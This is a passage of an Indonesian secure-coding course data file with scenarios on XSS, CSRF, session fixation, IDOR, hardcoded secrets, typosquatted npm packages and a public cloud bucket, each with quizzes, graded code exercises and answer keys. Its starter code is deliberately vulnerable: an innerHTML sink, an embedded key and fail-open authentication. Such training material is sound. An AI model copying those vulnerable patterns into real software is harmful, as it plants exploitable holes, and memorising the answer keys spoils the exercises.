            teks: "Muatan tersimpan dan berjalan otomatis di browser setiap pengunjung halaman, termasuk admin, tanpa perlu memancing korban mengklik tautan khusus.",
            benar: true,
            bahas: "Stored XSS adalah serangan persisten dari server tepercaya. Satu komentar bisa mengenai semua pembaca sampai dibersihkan.",
          },
          {
            teks: "Stored XSS hanya menyerang penulis komentar sendiri.",
            bahas: "Sebaliknya: ia menyerang pembaca lain, itulah daya rusaknya.",
          },
          {
            teks: "Reflected XSS selalu lebih parah karena memakai URL.",
            bahas: "Keduanya serius; stored umumnya berdampak lebih luas karena persisten dan otomatis.",
          },
        ],
      },
      {
        kind: "kode",
        judul: "Tahap 2 · Tampilkan komentar dengan aman",
        soal: "Perbaiki kode tampil komentar: buat elemen div dan isi dengan textContent dari komentar.isi, lalu tambahkan ke daftar. Jangan memakai innerHTML untuk data pengguna.",
        lang: "JavaScript",
        starter: `daftar.innerHTML += "<div>" + komentar.isi + "</div>"`,
        checks: [
          { label: "Memakai textContent untuk isi komentar", pattern: "textContent\\s*=\\s*komentar\\.isi" },
          { label: "Membuat elemen dengan createElement", pattern: "createElement\\(\\s*[\"']div[\"']\\s*\\)" },
          { label: "Tidak ada innerHTML", pattern: "^(?![\\s\\S]*innerHTML)[\\s\\S]*$" },
        ],
        hint: "const el = document.createElement(\"div\"); el.textContent = komentar.isi; daftar.appendChild(el).",
        solusi: `const el = document.createElement("div")
el.textContent = komentar.isi
daftar.appendChild(el)`,
        bahas: "textContent memperlakukan isi sebagai teks, bukan HTML, sehingga tag dan skrip di komentar tampil apa adanya tanpa berjalan. Bila HTML kaya memang dibutuhkan, gunakan sanitizer teruji seperti DOMPurify.",
      },
      {
        kind: "pilih",
        judul: "Tahap 3 · Lapisan pertahanan tambahan",
        soal: "Lapisan apa yang membatasi dampak XSS yang lolos di tempat lain?",
        opsi: [
          {
            teks: "Cookie sesi HttpOnly agar tidak terbaca skrip, CSP ketat yang melarang skrip inline/asing, dan sanitasi komentar lama yang sudah tersimpan.",
            benar: true,
            bahas: "Encoding output adalah perbaikan utama; HttpOnly dan CSP adalah jaring pengaman. Data lama yang sudah mengandung muatan harus dibersihkan juga.",
          },
          {
            teks: "Blokir kata script dari komentar.",
            bahas: "Daftar blokir kata mudah dilewati variasi encoding dan tag lain; encoding konteks adalah jawabannya.",
          },
          {
            teks: "Sembunyikan halaman moderasi dari admin.",
            bahas: "Admin tetap harus memoderasi; perbaiki tampilannya, bukan hilangkan fungsinya.",
          },
        ],
      },
    ],
    pembahasan: {
      akar: "Data pengguna dimasukkan ke DOM sebagai HTML tanpa encoding, cookie sesi terbaca skrip, dan tidak ada CSP.",
      langkah: [
        "Encoding output sesuai konteks di semua titik tampil; textContent untuk teks, sanitizer teruji untuk HTML kaya.",
        "Bersihkan komentar lama yang mengandung muatan dan cabut sesi admin yang mungkin dicuri.",
        "Cookie HttpOnly, Secure, SameSite; CSP ketat bertahap.",
        "Validasi input sebagai lapisan tambahan, bukan pengganti encoding.",
        "Uji XSS tersimpan/reflected/DOM dalam regresi keamanan.",
      ],
      hasil:
        "Komentar berbahaya fiktif tampil sebagai teks biasa, sesi admin yang dicuri dicabut, dan CSP memblokir skrip asing yang dicoba berikutnya.",
      pelajaran: [
        "XSS adalah masalah encoding output sesuai konteks, bukan sekadar penyaringan input.",
        "innerHTML dengan data pengguna adalah pola berbahaya yang harus dicari di seluruh kode.",
        "HttpOnly dan CSP membatasi dampak, encoding mencegahnya.",
      ],
    },
  },

  20: {
    judul: "Transfer berjalan hanya karena admin membuka halaman asing",
    org: "Aplikasi keuangan koperasi fiktif di Blitar",
    latar: [
      "Aplikasi keuangan memakai cookie sesi dan menerima POST transfer tanpa token anti-CSRF. Admin yang sedang login membuka halaman asing berisi formulir tersembunyi yang otomatis mengirim POST transfer ke aplikasi koperasi; browser menyertakan cookie sesi, dan transfer berjalan seolah admin yang memintanya.",
      "Cookie sesi juga tanpa SameSite, dan aksi sensitif tidak meminta konfirmasi ulang.",
    ],
    masalah:
      "CSRF memanfaatkan kepercayaan server pada cookie yang otomatis terkirim. Kamu harus memasang token dan SameSite dengan benar.",
    bukti: [
      {
        judul: "Formulir di halaman asing (konsep)",
        isi: `Formulir tersembunyi di situs asing otomatis POST ke
https://keuangan.koperasi-contoh.id/transfer
Browser menyertakan cookie sesi admin yang sedang login.
Server tidak memeriksa asal permintaan maupun token.`,
      },
      {
        judul: "Kondisi aplikasi",
        tabel: {
          kolom: ["Hal", "Kondisi"],
          baris: [
            ["Token anti-CSRF", "Tidak ada"],
            ["Cookie sesi", "Tanpa SameSite"],
            ["Konfirmasi ulang aksi sensitif", "Tidak ada"],
            ["Pemeriksaan Origin/Referer", "Tidak ada"],
          ],
        },
      },
    ],
    tahapan: [
      {
        kind: "pilih",
        judul: "Tahap 1 · Kenapa server tertipu",
        soal: "Kenapa server menganggap transfer itu sah?",
        opsi: [
          {
            teks: "Browser otomatis menyertakan cookie sesi pada request lintas situs, dan server hanya memeriksa cookie tanpa bukti permintaan berasal dari halamannya sendiri.",
            benar: true,
            bahas: "Inilah ambient authority: kredensial ikut terkirim tanpa niat pengguna. Token anti-CSRF membuktikan formulir berasal dari aplikasi sendiri karena situs asing tidak bisa membaca token itu.",
          },
          {
            teks: "Situs asing mencuri cookie admin terlebih dahulu.",
            bahas: "CSRF tidak perlu membaca cookie; browser yang menyertakannya. Itu bedanya dengan XSS.",
          },
          {
            teks: "Admin tanpa sadar menekan tombol transfer.",
            bahas: "Formulir tersembunyi terkirim otomatis tanpa interaksi admin.",
          },
        ],
      },
      {
        kind: "kode",
        judul: "Tahap 2 · Formulir dengan token anti-CSRF",
        soal: "Tulis formulir transfer POST berisi field tersembunyi _csrf dengan nilai token dari server, dan field jumlah serta tujuan.",
        lang: "HTML",
        starter: `<form method="POST" action="/transfer">
  <input name="jumlah">
  <button>Kirim</button>
</form>`,
        checks: [
          { label: "Method POST ke /transfer", pattern: "<form[^>]*method=[\"']POST[\"'][^>]*action=[\"']/transfer[\"']|<form[^>]*action=[\"']/transfer[\"'][^>]*method=[\"']POST[\"']", flags: "i" },
          { label: "Field tersembunyi _csrf", pattern: "<input[^>]*type=[\"']hidden[\"'][^>]*name=[\"']_csrf[\"']|<input[^>]*name=[\"']_csrf[\"'][^>]*type=[\"']hidden[\"']", flags: "i" },
          { label: "Nilai token dari server", pattern: "value=[\"']\\{\\{?\\s*csrf|value=[\"']\\$\\{|value=[\"']<%" },
        ],
        hint: "Tambahkan input type hidden name _csrf value token yang dirender server, misalnya value=\"{{csrfToken}}\". Server memverifikasi token ini pada setiap POST.",
        solusi: `<form method="POST" action="/transfer">
  <input type="hidden" name="_csrf" value="{{csrfToken}}">
  <input name="tujuan" required>
  <input name="jumlah" type="number" required>
  <button>Kirim</button>
</form>`,
        bahas: "Token acak per sesi yang hanya diketahui halaman aplikasi sendiri. Situs asing tidak bisa membaca token itu karena same-origin policy, sehingga formulir palsunya ditolak server.",
      },
      {
        kind: "pilih",
        judul: "Tahap 3 · Lapisan SameSite dan konfirmasi",
        soal: "Peran SameSite dan konfirmasi ulang dalam pertahanan CSRF?",
        opsi: [
          {
            teks: "SameSite=Lax/Strict membatasi cookie terkirim lintas situs, dan konfirmasi ulang kata sandi/MFA untuk transfer besar memastikan niat pengguna; keduanya melengkapi token, bukan menggantikannya sepenuhnya.",
            benar: true,
            bahas: "Defense in depth: token adalah kontrol utama, SameSite mengurangi paparan, dan re-autentikasi melindungi aksi paling sensitif bahkan dari sesi yang disalahgunakan.",
          },
          {
            teks: "SameSite saja cukup, token tidak diperlukan lagi di semua kasus.",
            bahas: "SameSite Lax masih mengizinkan sebagian request lintas situs dan tidak melindungi subdomain yang dikuasai penyerang; token tetap standar.",
          },
          {
            teks: "Konfirmasi ulang cukup karena admin akan sadar.",
            bahas: "Konfirmasi membantu aksi sensitif, tetapi tidak melindungi semua endpoint pengubah keadaan.",
          },
        ],
      },
    ],
    pembahasan: {
      akar: "Server mempercayai cookie yang otomatis terkirim lintas situs tanpa token anti-CSRF, SameSite, atau pemeriksaan origin.",
      langkah: [
        "Token anti-CSRF per sesi diverifikasi pada semua request pengubah keadaan.",
        "Cookie SameSite=Lax (Strict untuk area keuangan), Secure, HttpOnly.",
        "Pemeriksaan Origin/Referer sebagai lapisan tambahan.",
        "Re-autentikasi untuk transfer besar dan perubahan data sensitif.",
        "Method GET tidak mengubah keadaan; audit endpoint lama yang melanggar.",
      ],
      hasil:
        "Formulir asing fiktif ditolak karena token tidak cocok, dan transfer sah tetap berjalan normal dari aplikasi sendiri.",
      pelajaran: [
        "CSRF menyerang kepercayaan server pada cookie, bukan mencuri cookie.",
        "Token anti-CSRF membuktikan niat dan asal formulir.",
        "SameSite dan re-autentikasi adalah lapisan, bukan pengganti token.",
      ],
    },
  },

  21: {
    judul: "Sesi tidak pernah mati, ID sesi bisa ditanam penyerang",
    org: "Portal karyawan fiktif di Tangerang",
    latar: [
      "Portal karyawan menerima ID sesi dari URL, tidak mengganti ID sesi setelah login, dan sesi tidak kedaluwarsa berbulan-bulan. Penyerang bisa menanam ID sesi yang ia ketahui ke browser korban, menunggu korban login, lalu memakai ID yang sama. Logout juga tidak membatalkan sesi di server.",
      "Token sesi juga muncul di URL sehingga tercatat di log dan riwayat browser.",
    ],
    masalah:
      "Session fixation dan sesi abadi. Kamu harus merancang siklus hidup sesi yang benar.",
    bukti: [
      {
        judul: "Perilaku sesi saat ini",
        isi: `GET /portal?PHPSESSID=abc123 -> diterima, ID dari URL dipakai
Setelah login: ID sesi tetap abc123 (tidak dirotasi)
Logout: cookie dihapus di browser, sesi server tetap sah
Sesi terakhir aktif 4 bulan lalu masih bisa dipakai`,
      },
      {
        judul: "Kondisi cookie",
        tabel: {
          kolom: ["Hal", "Kondisi"],
          baris: [
            ["ID sesi di URL", "Diterima dan tercatat di log"],
            ["Timeout idle/absolut", "Tidak ada"],
            ["Pembatalan sesi di server", "Tidak ada"],
          ],
        },
      },
    ],
    tahapan: [
      {
        kind: "pilih",
        judul: "Tahap 1 · Session fixation",
        soal: "Kenapa menerima ID sesi dari URL dan tidak merotasinya setelah login berbahaya?",
        opsi: [
          {
            teks: "Penyerang menanam ID sesi yang ia ketahui ke korban; setelah korban login dengan ID itu, penyerang memakai ID yang sama yang kini sudah terautentikasi.",
            benar: true,
            bahas: "Fixation menyerang momen login. Rotasi ID sesi setelah autentikasi dan perubahan hak memutus hubungan antara ID tanam dan sesi sah.",
          },
          {
            teks: "ID sesi di URL membuat halaman lebih lambat dimuat.",
            bahas: "Masalahnya keamanan: tercatat di log, bocor lewat Referer, dan bisa ditanam.",
          },
          {
            teks: "ID sesi yang panjang tidak bisa ditanam.",
            bahas: "Panjang tidak relevan bila server menerima ID dari penyerang apa adanya.",
          },
        ],
      },
      {
        kind: "urut",
        judul: "Tahap 2 · Siklus hidup sesi yang benar",
        soal: "Urutkan perancangan siklus hidup sesi portal ini.",
        langkah: [
          "ID sesi hanya dari cookie Secure/HttpOnly/SameSite, tidak pernah dari URL",
          "Rotasi ID sesi setelah login dan setiap perubahan hak akses",
          "Timeout idle dan absolut yang wajar, sesi dicabut di server saat logout/ganti kata sandi",
          "Daftar sesi aktif per pengguna dengan kemampuan mencabut sesi mencurigakan dan alert perangkat baru",
        ],
        bahas: "Sesi adalah kredensial sementara: diterbitkan server, dirotasi pada momen penting, kedaluwarsa, dan bisa dicabut. Tanpa pencabutan server, logout hanyalah kosmetik.",
      },
      {
        kind: "kode",
        judul: "Tahap 3 · Cookie sesi yang benar",
        soal: "Tulis header Set-Cookie sesi dengan nilai acak contoh, Path=/, Secure, HttpOnly, SameSite=Lax, dan Max-Age 28800 (8 jam).",
        lang: "HTTP",
        starter: `Set-Cookie: sesi=abc123; Path=/`,
        checks: [
          { label: "Secure dan HttpOnly", pattern: "Set-Cookie:[^\\n]*Secure[^\\n]*HttpOnly|Set-Cookie:[^\\n]*HttpOnly[^\\n]*Secure", flags: "i" },
          { label: "SameSite=Lax atau Strict", pattern: "SameSite=(Lax|Strict)", flags: "i" },
          { label: "Max-Age 28800", pattern: "Max-Age=28800", flags: "i" },
        ],
        hint: "Set-Cookie: sesi=<acak>; Path=/; Secure; HttpOnly; SameSite=Lax; Max-Age=28800.",
        solusi: `Set-Cookie: sesi=9f2ac41bd7e84a1f; Path=/; Secure; HttpOnly; SameSite=Lax; Max-Age=28800`,
        bahas: "Cookie hanya berjalan di HTTPS, tidak terbaca skrip, dibatasi lintas situs, dan kedaluwarsa dalam 8 jam. Timeout idle di server melengkapinya.",
      },
    ],
    pembahasan: {
      akar: "ID sesi bisa ditanam lewat URL, tidak dirotasi setelah login, tidak kedaluwarsa, dan tidak bisa dicabut di server.",
      langkah: [
        "Tolak ID sesi dari URL; cookie Secure/HttpOnly/SameSite saja.",
        "Rotasi ID setelah login dan perubahan hak; ID acak kriptografis panjang.",
        "Timeout idle dan absolut, pencabutan server saat logout dan ganti kata sandi.",
        "Halaman sesi aktif dan alert login perangkat baru.",
        "JWT bila dipakai: umur pendek, refresh token bisa dicabut, jangan simpan data sensitif di klaim.",
      ],
      hasil:
        "ID tanam fiktif tidak lagi menjadi sesi sah setelah login, sesi lama kedaluwarsa, dan logout benar-benar mengakhiri sesi.",
      pelajaran: [
        "Momen login adalah momen rotasi sesi.",
        "Sesi tanpa kedaluwarsa dan pencabutan adalah kata sandi kedua yang tidak bisa diganti.",
        "Token di URL akan bocor lewat log dan Referer.",
      ],
    },
  },

  22: {
    judul: "Invoice pelanggan lain terbuka hanya dengan mengganti ID",
    org: "API layanan berlangganan fiktif di Jakarta",
    latar: [
      "API mengembalikan invoice berdasarkan ID tanpa memeriksa pemiliknya. Pelanggan yang mengganti /api/invoice/1001 menjadi 1002 membaca invoice pelanggan lain lengkap dengan alamat dan metode pembayaran terpotong. Endpoint daftar juga mengembalikan semua field database termasuk catatan internal, dan tidak ada rate limit sehingga ID bisa dipanen massal.",
      "Kunci API mitra juga punya hak yang sama dengan admin.",
    ],
    masalah:
      "BOLA/IDOR, data berlebih, dan tidak ada pembatasan laju. Kamu harus menerapkan otorisasi objek dan respons seminimal mungkin.",
    bukti: [
      {
        judul: "Request sebagai pelanggan biasa",
        isi: `GET /api/invoice/1002  (milik pelanggan lain)
-> 200 { id: 1002, nama: "...", alamat: "...",
         catatan_internal: "pelanggan bermasalah, awasi",
         kartu_terpotong: "**** 4412" }
10.000 request ID berurutan dalam 5 menit: tidak dibatasi`,
      },
      {
        judul: "Kondisi API",
        tabel: {
          kolom: ["Hal", "Kondisi"],
          baris: [
            ["Pemeriksaan pemilik objek", "Tidak ada"],
            ["Field respons", "Seluruh kolom database"],
            ["Rate limit", "Tidak ada"],
            ["Hak kunci API mitra", "Setara admin"],
          ],
        },
      },
    ],
    tahapan: [
      {
        kind: "pilih",
        judul: "Tahap 1 · BOLA/IDOR",
        soal: "Nama dan akar masalah invoice pelanggan lain yang terbuka ini?",
        opsi: [
          {
            teks: "Broken Object Level Authorization (BOLA/IDOR): API mengautentikasi pengguna tetapi tidak memeriksa apakah objek yang diminta miliknya.",
            benar: true,
            bahas: "Ini risiko API nomor satu versi OWASP. Setiap endpoint objek wajib memeriksa kepemilikan atau hak atas objek itu di server.",
          },
          {
            teks: "SQL injection karena ID berupa angka.",
            bahas: "Tidak ada query yang diubah di sini; masalahnya otorisasi objek yang hilang.",
          },
          {
            teks: "ID berurutan adalah akar masalahnya.",
            bahas: "ID acak hanya menyulitkan tebakan. Pemeriksaan pemilik adalah kontrolnya.",
          },
        ],
      },
      {
        kind: "kode",
        judul: "Tahap 2 · Periksa pemilik invoice",
        soal: "Tulis potongan handler: ambil invoice, bila invoice.pelangganId tidak sama dengan pengguna.id dan pengguna bukan admin, jawab 404 (agar tidak membocorkan keberadaan); selain itu kembalikan field aman saja (id, total, status).",
        lang: "JavaScript",
        starter: `const invoice = await db.invoice.findById(req.params.id)
res.json(invoice)`,
        checks: [
          { label: "Membandingkan pelangganId dengan pengguna", pattern: "invoice\\.pelangganId\\s*!==\\s*[\\w.]+\\.id" },
          { label: "Menjawab 404 atau 403 bila bukan pemilik", pattern: "status\\(\\s*(404|403)\\s*\\)" },
          { label: "Respons hanya field aman", pattern: "res\\.json\\(\\{[^}]*id[^}]*total[^}]*status|res\\.json\\(\\{[^}]*status[^}]*total" },
        ],
        hint: "if (invoice.pelangganId !== req.user.id && req.user.role !== \"admin\") return res.status(404).json({ error: \"tidak ditemukan\" }); lalu res.json({ id: invoice.id, total: invoice.total, status: invoice.status }).",
        solusi: `const invoice = await db.invoice.findById(req.params.id)
if (!invoice || (invoice.pelangganId !== req.user.id && req.user.role !== "admin")) {
  return res.status(404).json({ error: "tidak ditemukan" })
}
res.json({ id: invoice.id, total: invoice.total, status: invoice.status })`,
        bahas: "404 untuk objek bukan milik menyembunyikan keberadaannya. Respons dibatasi field yang memang dibutuhkan client, catatan internal tidak pernah keluar.",
      },
      {
        kind: "pilih",
        judul: "Tahap 3 · Rate limit dan hak kunci API",
        soal: "Lapisan tambahan yang benar untuk panen ID massal dan kunci mitra berhak admin?",
        opsi: [
          {
            teks: "Rate limit per pengguna/kunci dengan alert pola panen, dan kunci API mitra berhak seminimal mungkin per kebutuhan (scope), bisa dicabut dan dirotasi.",
            benar: true,
            bahas: "Rate limit memperlambat dan membuat panen terlihat. Scope kunci API membatasi dampak kebocoran kunci mitra.",
          },
          {
            teks: "Blokir semua request dari luar negeri.",
            bahas: "Penyerang memakai IP lokal/proksi dan pelanggan sah bisa bepergian; bukan kontrol yang tepat.",
          },
          {
            teks: "Enkripsi ID invoice di URL.",
            bahas: "Mengaburkan ID bukan otorisasi; ID terenkripsi yang bocor tetap bisa dipakai tanpa pemeriksaan pemilik.",
          },
        ],
      },
    ],
    pembahasan: {
      akar: "API tidak memeriksa kepemilikan objek, mengembalikan data berlebih, tanpa rate limit, dan kunci mitra berhak admin.",
      langkah: [
        "Otorisasi objek di setiap endpoint, diuji lintas pengguna secara otomatis.",
        "Respons seminimal mungkin dengan DTO/serializer eksplisit.",
        "Rate limit dan deteksi pola panen ID, alert.",
        "Scope kunci API seminimal mungkin, rotasi dan pencabutan, audit pemakaian.",
        "Validasi skema input dan batas ukuran/pagination daftar.",
      ],
      hasil:
        "Invoice pelanggan lain fiktif menjawab 404, panen ID tertahan rate limit dan memicu alert, kunci mitra tidak lagi setara admin.",
      pelajaran: [
        "BOLA adalah broken access control versi API; periksa pemilik setiap objek.",
        "Data yang tidak dikembalikan tidak bisa bocor.",
        "Kunci API adalah kredensial dengan hak; beri scope seminimal mungkin.",
      ],
    },
  },

  23: {
    judul: "Kunci API tertanam di kode dan aplikasi gagal terbuka",
    org: "Aplikasi inventaris fiktif di Semarang",
    latar: [
      "Kunci API pembayaran dan kata sandi database ditulis langsung di kode yang ter-push ke repo. Saat layanan autentikasi eksternal down, aplikasi memilih tetap mengizinkan akses agar operasional tidak berhenti (fail open). Error juga menampilkan stack trace lengkap ke pengguna.",
      "Dependensi tidak pernah diperbarui dan tidak ada pemindaian rahasia di CI.",
    ],
    masalah:
      "Secure coding dasar dilanggar di beberapa titik. Kamu harus memindahkan rahasia, mengubah kegagalan menjadi fail closed, dan membersihkan error.",
    bukti: [
      {
        judul: "Temuan code review",
        isi: `const KUNCI_BAYAR = "sk-live-contoh-9f31" // di repo
const DB_PASS = "rahasia123"
if (await cekAuthEksternal().catch(() => true)) { izinkanAkses() }
res.status(500).send(err.stack)`,
      },
      {
        judul: "Kondisi pendukung",
        tabel: {
          kolom: ["Hal", "Kondisi"],
          baris: [
            ["Secret scanning CI", "Tidak ada"],
            ["Pembaruan dependensi", "Tidak pernah sejak rilis"],
            ["Repo", "Dibagikan ke banyak kontraktor lama"],
          ],
        },
      },
    ],
    tahapan: [
      {
        kind: "pilih",
        judul: "Tahap 1 · Rahasia di kode",
        soal: "Langkah benar terhadap kunci yang sudah ter-push ke repo?",
        opsi: [
          {
            teks: "Anggap bocor: rotasi kunci dan kata sandi, pindahkan ke secret manager/environment, bersihkan riwayat repo, dan pasang secret scanning.",
            benar: true,
            bahas: "Menghapus dari commit terbaru tidak menarik salinan yang sudah beredar. Rotasi adalah perbaikan sebenarnya; penyimpanan rahasia di luar kode mencegah pengulangan.",
          },
          {
            teks: "Hapus barisnya dan commit ulang.",
            bahas: "Riwayat commit lama tetap memuat rahasia dan bisa dibaca siapa pun yang punya repo.",
          },
          {
            teks: "Ubah nama variabel agar tidak terlihat seperti kunci.",
            bahas: "Penyamaran bukan keamanan; pemindai dan manusia tetap menemukannya.",
          },
        ],
      },
      {
        kind: "pilih",
        judul: "Tahap 2 · Fail open saat auth down",
        soal: "Kenapa mengizinkan akses saat layanan autentikasi gagal berbahaya?",
        opsi: [
          {
            teks: "Penyerang cukup membuat layanan auth gagal untuk melewati pemeriksaan; sistem keamanan harus gagal tertutup (fail closed) untuk akses sensitif.",
            benar: true,
            bahas: "Fail secure berarti kegagalan komponen keamanan menolak akses, bukan mengizinkannya. Ketersediaan dikelola dengan redundansi auth, bukan membuka pintu.",
          },
          {
            teks: "Fail open membuat aplikasi lebih lambat.",
            bahas: "Dampaknya keamanan akses, bukan kecepatan.",
          },
          {
            teks: "Pengguna akan bingung karena tetap bisa masuk.",
            bahas: "Kebingungan pengguna bukan risiko utamanya; akses tanpa autentikasi yang jadi masalah.",
          },
        ],
      },
      {
        kind: "kode",
        judul: "Tahap 3 · Rahasia dari environment dan fail closed",
        soal: "Tulis potongan kode: ambil KUNCI_BAYAR dari process.env dan lempar error bila tidak ada; pemeriksaan auth yang gagal harus menolak akses (return false), bukan mengizinkan.",
        lang: "JavaScript",
        starter: `const KUNCI_BAYAR = "sk-live-contoh-9f31"
const boleh = await cekAuthEksternal().catch(() => true)`,
        checks: [
          { label: "Kunci dari process.env", pattern: "process\\.env\\.KUNCI_BAYAR" },
          { label: "Error bila env tidak ada", pattern: "if\\s*\\(\\s*!\\w+\\s*\\)\\s*throw|throw new Error" },
          { label: "Kegagalan auth menolak (catch false)", pattern: "catch\\(\\s*\\(\\s*\\)\\s*=>\\s*false\\s*\\)" },
          { label: "Tidak ada kunci tertanam", pattern: "^(?![\\s\\S]*sk-live)[\\s\\S]*$" },
        ],
        hint: "const KUNCI_BAYAR = process.env.KUNCI_BAYAR; if (!KUNCI_BAYAR) throw new Error(\"KUNCI_BAYAR belum diatur\"); const boleh = await cekAuthEksternal().catch(() => false).",
        solusi: `const KUNCI_BAYAR = process.env.KUNCI_BAYAR
if (!KUNCI_BAYAR) throw new Error("KUNCI_BAYAR belum diatur")
const boleh = await cekAuthEksternal().catch(() => false)
if (!boleh) return res.status(401).json({ error: "tidak terautentikasi" })`,
        bahas: "Rahasia hidup di environment/secret manager, aplikasi menolak start tanpa rahasia, dan kegagalan auth menolak akses.",
      },
    ],
    pembahasan: {
      akar: "Rahasia tertanam di kode, kegagalan auth membuka akses, error membocorkan stack trace, dan dependensi tidak terawat.",
      langkah: [
        "Rotasi semua rahasia yang pernah di repo, pindah ke secret manager, secret scanning di CI dan pre-commit.",
        "Fail closed untuk autentikasi/otorisasi; redundansi layanan auth untuk ketersediaan.",
        "Error generik ke pengguna, detail di log server dengan request ID.",
        "Allow-list validasi input, code review keamanan, SAST dan pembaruan dependensi terjadwal.",
        "Prinsip secure by default pada konfigurasi dan template proyek baru.",
      ],
      hasil:
        "Kunci lama fiktif tidak berlaku lagi, gangguan auth tidak lagi membuka akses, dan CI menolak commit berisi rahasia.",
      pelajaran: [
        "Rahasia di repo adalah rahasia yang sudah dibagikan; rotasi adalah perbaikannya.",
        "Gagal tertutup adalah sifat sistem keamanan yang benar.",
        "Stack trace adalah peta internal yang tidak boleh diberikan ke pengguna.",
      ],
    },
  },

  24: {
    judul: "Paket npm palsu dan innerHTML dari data API",
    org: "Dashboard internal fiktif di Jakarta, JavaScript",
    latar: [
      "Dashboard memuat nama pengguna dari API lalu memasukkannya dengan innerHTML, membuka DOM XSS. Tim juga memasang paket npm dengan nama mirip paket populer yang ternyata typosquatting, dan lockfile tidak pernah ditinjau. Skrip analitik pihak ketiga dimuat tanpa SRI dan bisa membaca seluruh halaman.",
      "Token sesi disimpan di localStorage sehingga XSS apa pun bisa mencurinya.",
    ],
    masalah:
      "Keamanan JavaScript runtuh di tiga titik: sink berbahaya, rantai pasok, dan penyimpanan token. Kamu harus memperbaikinya berurutan.",
    bukti: [
      {
        judul: "Kode dan dependensi",
        isi: `el.innerHTML = "Halo, " + data.namaPengguna // dari API
localStorage.setItem("token", tokenSesi)
npm install lodashh   // nama mirip, bukan paket resmi
<script src="https://cdn-asing.example/analitik.js"></script>`,
      },
      {
        judul: "Kondisi",
        tabel: {
          kolom: ["Hal", "Kondisi"],
          baris: [
            ["Lockfile", "Ada, tidak pernah ditinjau perubahannya"],
            ["Audit dependensi", "Tidak dijalankan"],
            ["CSP", "Tidak ada"],
          ],
        },
      },
    ],
    tahapan: [
      {
        kind: "pilih",
        judul: "Tahap 1 · DOM XSS dan token di localStorage",
        soal: "Kenapa kombinasi innerHTML dari data API dan token di localStorage sangat berbahaya?",
        opsi: [
          {
            teks: "Data berisi HTML/skrip berjalan di halaman (DOM XSS), dan skrip itu bisa membaca token dari localStorage lalu mengirimnya keluar; cookie HttpOnly tidak bisa dibaca skrip.",
            benar: true,
            bahas: "Sink berbahaya plus token yang terbaca skrip adalah rantai pencurian sesi lengkap. textContent menutup sink, cookie HttpOnly menutup pembacaan token.",
          },
          {
            teks: "localStorage membuat halaman lambat dimuat.",
            bahas: "Masalahnya paparan token ke skrip apa pun di halaman, bukan kecepatan.",
          },
          {
            teks: "innerHTML hanya berbahaya bila datanya dari pengguna lain.",
            bahas: "Data API bisa berisi input pengguna lain yang tersimpan; sumbernya tidak membuat sink aman.",
          },
        ],
      },
      {
        kind: "kode",
        judul: "Tahap 2 · Tampilkan nama dengan aman",
        soal: "Perbaiki kode sapaan: isi elemen dengan textContent berisi Halo dan nama pengguna, tanpa innerHTML.",
        lang: "JavaScript",
        starter: `el.innerHTML = "Halo, " + data.namaPengguna`,
        checks: [
          { label: "Memakai textContent", pattern: "el\\.textContent\\s*=" },
          { label: "Menyertakan nama pengguna", pattern: "data\\.namaPengguna" },
          { label: "Tidak ada innerHTML", pattern: "^(?![\\s\\S]*innerHTML)[\\s\\S]*$" },
        ],
        hint: "el.textContent = \"Halo, \" + data.namaPengguna.",
        solusi: `el.textContent = "Halo, " + data.namaPengguna`,
        bahas: "Nama ditampilkan sebagai teks apa adanya. Tag atau skrip di dalamnya tidak berjalan.",
      },
      {
        kind: "pilih",
        judul: "Tahap 3 · Paket typosquatting",
        soal: "Penanganan benar paket bernama mirip yang sudah terpasang?",
        opsi: [
          {
            teks: "Hapus paket, periksa apakah ia menjalankan kode saat instalasi dan apa yang diaksesnya, rotasi rahasia yang mungkin terpapar, lalu pasang paket resmi dengan lockfile yang ditinjau dan audit dependensi di CI.",
            benar: true,
            bahas: "Paket jahat bisa menjalankan skrip instalasi dan mencuri rahasia lingkungan build. Menghapus saja tidak cukup tanpa menilai paparan.",
          },
          {
            teks: "Biarkan bila aplikasi tetap berjalan normal.",
            bahas: "Paket jahat memang dirancang tidak mengganggu fungsi sambil mencuri data.",
          },
          {
            teks: "Ganti namanya di package.json agar terlihat resmi.",
            bahas: "Nama tampilan tidak mengubah kode yang terpasang.",
          },
        ],
      },
    ],
    pembahasan: {
      akar: "Sink innerHTML untuk data tak tepercaya, token terbaca skrip, dependensi typosquatting, dan skrip pihak ketiga tanpa integrity/CSP.",
      langkah: [
        "textContent untuk teks, sanitizer teruji untuk HTML kaya, hindari eval dan sink berbahaya, Trusted Types bila memungkinkan.",
        "Sesi di cookie HttpOnly Secure SameSite, bukan localStorage.",
        "Hapus paket palsu, nilai paparan, rotasi rahasia build, lockfile ditinjau, npm audit dan pin versi di CI.",
        "SRI untuk skrip pihak ketiga atau host sendiri, CSP ketat.",
        "postMessage dengan pemeriksaan origin bila dipakai.",
      ],
      hasil:
        "DOM XSS fiktif tertutup, token tidak lagi terbaca skrip, dan dependensi palsu terdeteksi audit sebelum rilis berikutnya.",
      pelajaran: [
        "Setiap innerHTML dengan data adalah pertanyaan keamanan yang harus dijawab.",
        "Token yang bisa dibaca JavaScript akan dicuri oleh XSS pertama.",
        "Nama paket yang mirip adalah serangan rantai pasok yang nyata; lockfile dan audit adalah pertahanannya.",
      ],
    },
  },

  25: {
    judul: "Bucket publik berisi KTP pelanggan, IAM serba boleh",
    org: "Startup jasa fiktif di Jakarta, cloud",
    latar: [
      "Dokumen verifikasi pelanggan termasuk foto KTP tersimpan di object storage yang ternyata bisa dibaca publik tanpa login. Kunci akses cloud pengembang punya izin administrator penuh dan pernah ter-commit ke repo. Server juga bisa diakses metadata instance dari aplikasi web yang rentan SSRF.",
      "Tidak ada log audit cloud yang dipantau.",
    ],
    masalah:
      "Kesalahan konfigurasi cloud membuka data sensitif. Kamu harus menutup akses, menilai paparan, dan menerapkan least privilege.",
    bukti: [
      {
        judul: "Temuan konfigurasi cloud",
        isi: `Bucket dokumen-verifikasi: public-read, berisi foto KTP
IAM user pengembang: AdministratorAccess, kunci di repo lama
Metadata instance: IMDSv1 aktif, bisa dijangkau dari aplikasi
Cloud audit log: aktif, tidak pernah dibaca`,
      },
      {
        judul: "Skala data",
        tabel: {
          kolom: ["Hal", "Nilai"],
          baris: [
            ["Dokumen di bucket", "±12.000 foto KTP dan KK"],
            ["Bucket publik sejak", "±4 bulan"],
            ["Unduhan anonim tercatat", "Ada, dari beberapa IP asing"],
          ],
        },
      },
    ],
    tahapan: [
      {
        kind: "urut",
        judul: "Tahap 1 · Urutan respons bucket publik",
        soal: "Urutkan langkah respons terhadap bucket publik berisi KTP ini.",
        langkah: [
